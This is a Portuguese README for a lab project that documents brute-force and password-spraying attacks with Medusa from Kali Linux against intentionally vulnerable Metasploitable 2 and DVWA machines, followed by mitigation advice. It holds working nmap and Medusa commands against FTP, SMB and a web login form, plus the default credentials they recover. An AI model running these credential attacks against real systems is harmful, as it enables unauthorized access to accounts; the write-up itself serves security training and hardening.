# Kali-Linux-e-Medusa
Projeto pratico utilizando Kali Linux e a ferramenta Medusa  

## 📋 Sobre o Projeto
Este repositório documenta um laboratório prático de auditoria de credenciais e análise de vulnerabilidades de autenticação utilizando a ferramenta *Medusa* no *Kali Linux* contra ambientes intencionalmente vulneráveis (*Metasploitable 2* e *DVWA*).


### 🎯 Objetivos
- Compreender o funcionamento de ataques de força bruta e password spraying em diferentes protocolos.
- Praticar a criação de wordlists personalizadas e automação de testes em ambiente isolado.
- Documentar evidências técnicas de forma estruturada para portfólio.
- Propor medidas práticas de mitigação e endurecimento (hardening).


## 🖥️ Topologia e Configuração do Ambiente

O laboratório foi configurado no *Oracle VirtualBox* utilizando uma rede *Host-Only / Rede Interna* para garantir isolamento total da internet e da rede doméstica.

| Máquina Virtual | Função | Sistema / Aplicação | Endereço IP (Exemplo) |
| :--- | :--- | :--- | :--- |
| *Atacante* | Execução dos testes | Kali Linux | 192.168.56.101 |
| *Alvo* | Serviços vulneráveis | Metasploitable 2 / DVWA | 192.168.56.102 |


### Ferramentas Utilizadas
- *Kali Linux*
- *Metasploitable 2* (serviços FTP e SMB) e *DVWA* (formulário web)
- *Nmap* (reconhecimento de portas e serviços)
- *Medusa* (auditoria de autenticação)
- *Smbclient / Navegador / Cliente FTP* (validação dos acessos obtidos)


## 🔍 1. Reconhecimento Inicial

Antes dos testes de autenticação, foi realizada uma varredura para identificar portas abertas e serviços ativos no alvo:

bash
nmap -sV -p 21,80,139,445 192.168.56.102


*Principais serviços identificados:*
- 21/tcp – FTP (vsftpd)
- 80/tcp – HTTP (DVWA)
- 139/445/tcp – SMB (Samba)


## 📂 2. Criação das Wordlists

Para manter os testes rápidos e controlados, foram criadas listas reduzidas de usuários e senhas no diretório do projeto:

bash
# Exemplo de criação de wordlist de usuários
cat << EOF > users.txt
admin
msfadmin
user
guest
test
EOF

# Exemplo de criação de wordlist de senhas
cat << EOF > passwords.txt
123456
admin
password
msfadmin
toor
EOF


## ⚔️ 3. Cenários de Teste Executados

### Cenário A: Força Bruta no Serviço FTP
Teste automatizado combinando listas de usuários e senhas contra o serviço FTP:

bash
medusa -h 192.168.56.102 -U users.txt -P passwords.txt -M ftp -t 4

- *Resultado encontrado:* ACCOUNT FOUND: [ftp] Host: 192.168.56.102 User: msfadmin Password: msfadmin [SUCCESS]
- *Validação:* Acesso confirmado via ftp 192.168.56.102.


### Cenário B: Password Spraying e Enumeração em SMB
Testes direcionados ao protocolo SMB utilizando uma senha comum contra múltiplos usuários (reduzindo ruído e risco de bloqueio em cenários reais):

bash
medusa -h 192.168.56.102 -U users.txt -p msfadmin -M smbnt -t 4

- *Validação do acesso:*
bash
smbclient -L //192.168.56.102 -U msfadmin


### Cenário C: Força Bruta em Formulário Web (DVWA)
Automação de tentativas de login na aplicação web DVWA (nível de segurança Low), informando o caminho do formulário, parâmetros e mensagem de erro/sucesso:

bash
medusa -h 192.168.56.102 -u admin -P passwords.txt -M http -m DIR:/dvwa/login.php -m FORM:"username=^USER^&password=^PASS^&Login=Login" -m DENY-SIGNAL:"Login failed"

- *Validação:* Login realizado com sucesso pela interface web do DVWA.


## 🛡️ 5. Análise de Riscos e Medidas de Mitigação

Os testes tiveram êxito devido a falhas comuns de configuração e política de acesso. Para mitigar esses riscos em ambientes reais, recomenda-se:

1. *Política de Senhas Fortes:* Exigir senhas longas, complexas e únicas, eliminando credenciais padrão (admin/admin, msfadmin/msfadmin).
2. *Autenticação Multifator (MFA):* Adicionar um segundo fator de autenticação para impedir o acesso mesmo quando a senha é comprometida.
3. *Bloqueio de Conta e Rate Limiting:* Limitar o número de tentativas falhas por minuto/IP e aplicar bloqueio temporário progressivo.
4. *Ferramentas de Prevenção (ex.: Fail2Ban / WAF):* Monitorar logs de autenticação e bloquear automaticamente IPs com comportamento suspeito.
5. *Desativação de Serviços Legados:* Substituir protocolos inseguros como FTP por alternativas criptografadas (SFTP/FTPS) e restringir o acesso ao SMB apenas à rede interna autorizada.
6. *Monitoramento e Alertas:* Centralizar logs (SIEM) para detectar picos de falhas de login (password spraying ou brute force).
